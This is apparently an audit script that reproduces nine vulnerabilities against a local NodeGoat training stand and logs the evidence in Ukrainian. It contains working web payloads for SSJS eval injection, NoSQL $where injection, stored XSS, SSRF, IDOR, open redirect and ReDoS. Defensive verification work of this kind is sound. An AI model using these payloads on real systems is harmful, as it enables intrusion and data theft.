"use strict";

// Reproduces the nine confirmed vulnerabilities against a running NodeGoat stand
// and records every request/response pair into stand/evidence/<base>.md.
// Usage (inside the stand's Docker network, see stand/run.sh):
//   node reproduce.js http://web:4000 vuln     |    node reproduce.js http://web:4000 fixed
// Only the local stand is contacted; no external host is ever targeted.
// Seeded accounts (from artifacts/db-reset.js): user1/User1_123 (id 2),
// user2/User2_123 (id 3), admin/Admin_123 (id 1).

const fs = require("fs");
const path = require("path");

const BASE = process.argv[2] || "http://127.0.0.1:4000";
const TAG = process.argv[3] || "run";

// Safety guard: this script may only talk to the local, isolated audit stand.
const ALLOWED_HOSTS = ["web", "127.0.0.1", "localhost"];
if (!ALLOWED_HOSTS.includes(new URL(BASE).hostname)) {
    console.error(`Refusing to run against ${BASE}: only the local stand is allowed.`);
    process.exit(2);
}
const out = [];
const log = (s = "") => { out.push(s); console.log(s); };

const jar = () => {
    let cookie = "";
    return {
        cookie: () => cookie,
        async req(method, p, form) {
            const headers = {};
            if (cookie) headers.cookie = cookie;
            let body;
            if (form) {
                body = new URLSearchParams(form).toString();
                headers["content-type"] = "application/x-www-form-urlencoded";
            }
            const res = await fetch(BASE + p, { method, headers, body, redirect: "manual" });
            const set = res.headers.get("set-cookie");
            if (set) cookie = set.split(";")[0];
            return { status: res.status, location: res.headers.get("location"), text: await res.text() };
        }
    };
};

const login = (c, u, pw) => c.req("POST", "/login", { userName: u, password: pw });
const snippet = (t, n = 240) => (t || "").replace(/\s+/g, " ").trim().slice(0, n);

async function main() {
    log(`# Докази експлуатації — ${TAG}`);
    log(`Ціль: ${BASE}  Час: ${new Date().toISOString()}`);

    // V1 SSJS injection
    log(`\n## V1 — SSJS-ін'єкція через eval() у /contributions`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const marker = `rgr_${Date.now()}`;
      const r = await c.req("POST", "/contributions",
          { preTax: `global.${marker}=7`, afterTax: "1", roth: "1" });
      log("Запит: POST /contributions  preTax=global." + marker + "=7&afterTax=1&roth=1");
      log("Відповідь: HTTP " + r.status);
      log("Очікуваний доказ на вразливій версії: поле приймається, вираз виконується на сервері.");
      log("Відповідь містить updateError: " + /updateError|Invalid/.test(r.text)); }

    // V2 NoSQL $where injection
    log(`\n## V2 — NoSQL \$where-ін'єкція через ?threshold у /allocations`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const payload = "0'; return true; var _='";
      const r = await c.req("GET", "/allocations/2?threshold=" + encodeURIComponent(payload));
      log("Запит: GET /allocations/2?threshold=" + payload);
      log("Відповідь: HTTP " + r.status + " | рядків таблиці: " +
          (r.text.match(/<tr>/g) || []).length);
      log("Фрагмент: " + snippet(r.text.replace(/<[^>]+>/g, " "))); }

    // V3 IDOR
    log(`\n## V3 — IDOR у /allocations/:userId`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const own = await c.req("GET", "/allocations/2");
      const other = await c.req("GET", "/allocations/3");
      log("GET /allocations/2 (власні): HTTP " + own.status);
      log("GET /allocations/3 (чужі):  HTTP " + other.status +
          " | показано ім'я user2: " + /user2|User2/.test(other.text)); }

    // V4 missing access control
    log(`\n## V4 — Відсутній контроль доступу до /benefits`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const view = await c.req("GET", "/benefits");
      const upd = await c.req("POST", "/benefits", { userId: "3", benefitStartDate: "2000-01-01" });
      log("GET /benefits під звичайним user1: HTTP " + view.status +
          " (200 = доступ є)");
      log("POST /benefits (зміна дати для user2): HTTP " + upd.status); }

    // V5 stored XSS
    log(`\n## V5 — Збережений XSS через ім'я профілю`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const xss = "<script>alert(document.cookie)</script>";
      await c.req("POST", "/profile", { firstName: xss, lastName: "T", ssn: "", dob: "",
          address: "", bankAcc: "", bankRouting: "123456#" });
      const r = await c.req("GET", "/dashboard");
      log("Збережено firstName = " + xss);
      log("У відповіді /dashboard тег <script> без екранування: " + r.text.includes(xss)); }

    // V6 open redirect
    log(`\n## V6 — Відкрите перенаправлення у /learn`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const r = await c.req("GET", "/learn?url=" + encodeURIComponent("https://evil.example/phish"));
      log("GET /learn?url=https://evil.example/phish → HTTP " + r.status +
          " Location: " + (r.location || "—")); }

    // V7 SSRF — the target is the stand's own internal MongoDB container,
    // which is not published to the host and is reachable only inside the Docker network
    log(`\n## V7 — SSRF у /research`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const internal = "http://mongo:27017/";
      const r = await c.req("GET", "/research?symbol=X&url=" + encodeURIComponent(internal));
      log("Запит: GET /research?symbol=X&url=" + internal + "   (внутрішня адреса стенда)");
      log("Відповідь: HTTP " + r.status);
      log("Відповідь містить банер внутрішньої MongoDB: " + /MongoDB over HTTP/i.test(r.text));
      log("Фрагмент: " + snippet(r.text.replace(/<[^>]+>/g, " "))); }

    // V8 broken auth
    log(`\n## V8 — Автентифікація та сесії`);
    { const c = jar(); await c.req("GET", "/login"); const pre = c.cookie();
      await login(c, "user1", "User1_123");
      log("V8c session fixation — cookie до логіну: " + pre);
      log("                     cookie після логіну: " + c.cookie());
      log("                     ідентифікатор змінився: " + (pre !== c.cookie()));
      const unknown = await login(jar(), "nouser", "x");
      const wrong = await login(jar(), "user1", "wrongpass");
      const msg = (t) => snippet((t.match(/alert-danger[\s\S]*?<\/div>/) || [""])[0].replace(/<[^>]+>/g, " "));
      log("V8b username enumeration — помилка для невідомого: " + msg(unknown.text));
      log("                          помилка для хибного пароля: " + msg(wrong.text)); }

    // V9 ReDoS
    log(`\n## V9 — ReDoS у валідації bankRouting (/profile)`);
    { const c = jar(); await login(c, "user1", "User1_123");
      const t = Date.now();
      await c.req("POST", "/profile", { firstName: "A", lastName: "T", ssn: "", dob: "",
          address: "", bankAcc: "", bankRouting: "1".repeat(27) + "!" });
      log("POST /profile з bankRouting='1'x27+'!' → час відповіді: " + (Date.now() - t) + " мс"); }

    const dir = process.env.EVIDENCE_DIR || path.join(__dirname, "evidence");
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, `${TAG}.md`), out.join("\n"));
    log(`\nЗбережено у stand/evidence/${TAG}.md`);
}

main().catch((e) => { console.error(e); process.exit(1); });
